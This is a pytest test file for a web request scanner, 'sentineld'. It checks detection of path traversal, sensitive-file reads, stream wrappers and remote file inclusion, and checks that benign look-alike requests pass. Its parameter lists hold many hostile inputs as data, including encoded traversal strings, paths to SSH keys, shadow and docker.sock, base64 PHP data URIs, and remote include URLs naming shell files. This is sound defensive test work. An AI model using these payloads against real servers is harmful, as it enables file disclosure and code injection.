"""Paths, files and remote inclusion: disguises and absolute paths, next to requests that resemble them."""
import time
from urllib.parse import quote

import pytest

from sentineld import Severity, scan_request


def found(target, body=None):
    return {f.technique for f in scan_request("GET", target, None, body) if f.severity >= Severity.MEDIUM}


@pytest.mark.parametrize("value", [
    "%%32%65%%32%65%%32%66%%32%65%%32%65%%32%66notes",               # digits of the escape encoded
    "%%32%%65%%32%%65%%32%%66%%32%%65%%32%%65%%32%%66notes",         # and a sign too many before each
    "..%%35%%63..%%35%%63notes",
    "%25252e%25252e%25252f%25252e%25252e%25252fnotes",
    "..%fc%80%80%80%80%af..%fc%80%80%80%80%afnotes",
    "%c0.%c0./%c0.%c0./notes",
    "..%bg%qf..%bg%qfnotes",
    "0x2e0x2e0x2f0x2e0x2e0x2fnotes",
    "..2f..2f..2fnotes",
    "..%0a/..%0a/notes",
    "..%01/..%01/notes",
    "./uploads/a/../../notes.txt",
])
def test_disguised_steps_up(value):
    assert "dot_dot_slash" in found("/view?doc=" + value)


@pytest.mark.parametrize("target, technique", [
    ("/img/..%2fnotes.html", "encoded_dot_segment"),
    ("/img/..%252fnotes.html", "encoded_dot_segment"),
    ("/img/%2e%2e/notes", "encoded_dot_segment"),
    ("/.%2e/notes", "encoded_dot_segment"),
    ("/shop/..;/console", "path_climb"),
    ("/static../notes.txt", "path_climb"),
    ("/ui/..\\src\\a", "path_climb"),
    ("/x/;/WEB-INF/web.xml", "private_file"),
    ("/.psql_history", "private_file"),
    ("/.config/gcloud/a.db", "private_file"),
    ("/.dockerenv", "server_file"),
])
def test_request_path(target, technique):
    assert technique in found(target)


SERVER_FILES = [
    ("\\etc\\passwd", "sensitive_file"), ("etc/shadow", "sensitive_file"), ("/private/etc/hosts", "sensitive_file"),
    ("/run/secrets/mail_key", "sensitive_file"), ("/var/run/docker.sock", "sensitive_file"), ("/dev/fd/7", "server_file"),
    ("/var/www/shop/settings.php", "server_file"), ("/usr/local/nginx/conf/shop.conf", "server_file"),
    ("/usr/share/tomcat9/conf/server.xml", "server_file"), ("/opt/shop/logs/access_log", "server_file"),
    ("/opt/shop/config/secrets.yml", "server_file"), ("/srv/shop/.env.old", "server_file"), ("/app/config/database.yml", "server_file"),
    ("/tmp/sess_0a1b2c", "server_file"), ("/home/shop/app.ini", "server_file"),
    ("/Library/Preferences/com.example.a.plist", "server_file"), ("/Users/eda/Library/Keychains/a.keychain-db", "server_file"),
    ("/home/eda/.zsh_history", "private_file"), ("~/.ssh/id_ed25519", "private_file"), ("~eda/.netrc", "private_file"),
    ("/home/eda/.config/gcloud/a.db", "private_file"), ("META-INF/context.xml", "private_file"), ("conf/tomcat-users.xml", "private_file"),
    ("C:\\inetpub\\logs\\LogFiles\\W3SVC1\\u_ex261228.log", "windows_file"), ("C:/xampp/apache/conf/shop/k7.conf", "windows_file"),
    ("C:\\Program Files\\Shop Server\\server.ini", "windows_file"), ("C:\\ProgramData\\Shop\\shop.properties", "windows_file"),
    ("C:\\Users\\eda\\AppData\\Roaming\\Shop\\key.pem", "windows_file"), ("%WINDIR%\\php.ini", "windows_file"),
    ("\\xampp\\php\\k7.ini", "windows_file"), ("\\\\files.example\\c$\\a", "windows_file"), ("\\\\files.example\\pub\\a.dll", "windows_file"),
    ("\\\\?\\D:\\a", "windows_file"), ("c:\\winnt\\system32\\cmd.exe", "sensitive_file"),
]


@pytest.mark.parametrize("value, technique", SERVER_FILES)
def test_full_path_of_a_server_file(value, technique):
    assert technique in found("/view?page=1&doc=" + quote(value, safe="") + "&lang=tr")
    assert technique in found("/view", "doc=" + quote(value, safe=""))


@pytest.mark.parametrize("value", [
    "file:///home/eda/a", "file://localhost/etc/hosts", "file:/opt/a", "view-source:file:///srv/a", "jar:file:///a.jar!/b",
    "jar:https://a.example/b.jar!/c", "classpath:application.yml", "unix:///var/run/a.sock", "php://output", "rar://a.rar",
    "data:;base64,PD9waHAgMTs=", "data:image/png;base64,PD89MT8+", "data:application/x-httpd-php;base64,YQ==",
])
def test_wrappers(value):
    assert "stream_wrapper" in found("/view?doc=" + quote(value, safe=""))


@pytest.mark.parametrize("query", [
    "template=http://a.example/x.php", "tpl_file=https://a.example/x.inc", "conf[skin]=http://a.example/x.txt",
    "file=http://a.example/x.php", "lang=ftp://a.example/x.phtml", "page=http://a.example/x.txt?", "page=http://a.example/x.jpg%3F%3F",
    "view=http://a.example/shell.txt", "path=http://a.example/b/c99.php", "abs_path=http://a.example/", "conf[root_path]=ftp://a.example/x",
    "GLOBALS[a]=http://a.example/", "lib_dir=http://a.example/x",
])
def test_remote_file_inclusion(query):
    assert "remote_include" in found("/index.php?id=3&" + query)


def test_remote_file_inclusion_in_json():
    assert "remote_include" in found("/render", '{"id": 3, "template": "http://a.example/x.php"}')


def test_upload_that_climbs():
    body = '--b\r\nContent-Disposition: form-data; name="f"; filename="%s"\r\n\r\nhi\r\n--b--'
    assert "dot_dot_slash" in found("/upload", body % "../pub/a.txt")
    assert "dot_dot_slash" not in found("/upload", body % "a..b.txt")


@pytest.mark.parametrize("target", [
    # addresses of other sites
    "/go?url=https://a.example/index.php", "/login?next=https://a.example/a/b.php", "/share?page=https://a.example/post.php?id=4",
    "/stat?landing_page=https://a.example/index.php", "/stat?page_location=https%3A%2F%2Fa.example%2Findex.php%3Fid%3D3",
    "/import?file=https://a.example/data.csv", "/import?file=https://a.example/notes.txt", "/import?file=https://a.example/setup.py",
    "/img?file=https://a.example/shell-beach.jpg", "/img?image_file=https://a.example/seashell.jpg?w=30",
    "/embed?template=https://a.example/mail.html", "/embed?layout=https://a.example/a.css", "/config?base_path=https://a.example/",
    # files of the visitor, and places on the site
    "/files?path=/home/ali/belgeler/cv.pdf", "/upload?name=C:%5Cfakepath%5Ccv.pdf", "/upload?name=C:%5CUsers%5CAli%5CDocuments%5Cnotlar.txt",
    "/files?path=%5C%5Csunucu%5Cortak%5Crapor.docx", "/home/index.php", "/app/config.json", "/users/ali/library/kitap.db",
    "/library/logs/index.html", "/edit?path=docs/../guide/intro", "/edit?path=docs/../intro.md", "/view?img=a/../logo.png", "/api/chat_history", "/wiki/Bash_history",
    "/repo/raw/main/php.ini", "/repo/blob/main/config/database.yml", "/swagger?url=/app/openapi.yaml",
    # dots and percent signs
    "/songs/wait...", "/wait../", "/files/v1..v2%2Fdiff", "/files/a%2Fb%2Fc.txt", "/compare/main...feature%2Fx", "/npm/@a%2fb",
    "/tag/100%%30", "/products/50%25-indirim", "/dl?f=2026..2027/plan.xlsx", "/a?range=1../2..", "/docs/../README.md",
    # searches
    "/ara?q=httpd.conf", "/ara?q=php.ini+upload_max_filesize", "/ara?q=/etc/hosts+nedir", "/ara?q=/var/log/syslog+doldu+ne+yapmal%C4%B1",
    "/ara?q=C:%5CWindows%5CSystem32+silersem+ne+olur", "/ara?q=/usr/local/bin+vs+/usr/bin", "/ara?q=what+is+/proc/cpuinfo",
    "/ara?q=file://+ile+a%C3%A7%C4%B1lan+sayfa",
])
def test_ordinary_requests_stay_quiet(target):
    assert not found(target)


@pytest.mark.parametrize("text", [
    "Edit /etc/php/8.2/fpm/php.ini and restart the service.", "Open ~/.zshrc and add the line", "import a from '../b.js'",
    "See C:\\Program Files\\App\\config.ini for the options", "Use file:///path/to/file in the browser", "jar: unable to open",
    "Loglar /var/www/logs/error.log dosyasında", "hmm.. /ok .. /peki .. /tamam", "the path is a/../b", "npm run build --prefix ../app",
])
def test_text_about_files_stays_quiet(text):
    assert not found("/ara?q=" + quote(text, safe=""))
    assert not found("/note", "text=" + quote(text, safe=""))


@pytest.mark.parametrize("unit", [
    "=a/../", "/a/..", "..;", "/.%2e", "/..%25", "%%32", "%%32%%66", "%c0.", "0x2e", "0x2e0x2f", "..\x01", 'filename="../', "=/var/www/a.", "=/opt/a/",
    "=/home/a/a/", "=/app/a", "/access_log", "=c:\\windows\\", "c:\\windows\\a.", "=c:\\users\\a\\", "=\\windows\\", "=\\\\a\\a.", "=~a/", "/.config/",
    "/.a_history", "=/a/web-inf/", "=a\\", "&file=http://a.php", "&a.template=http://", "&a_", "&conf[root_path]", "&conf[", '{"file":"http://',
    "&page=http://a/shell", "=file:/", "=classpath:a/", "=unix:/a", "data:a;base64,", "=/library/logs/",
])
def test_hostile_input_stays_linear(unit):
    start = time.perf_counter()
    for before in ("", "/", "="):
        scan_request("GET", before + unit * (100_000 // len(unit)))
    assert time.perf_counter() - start < 6
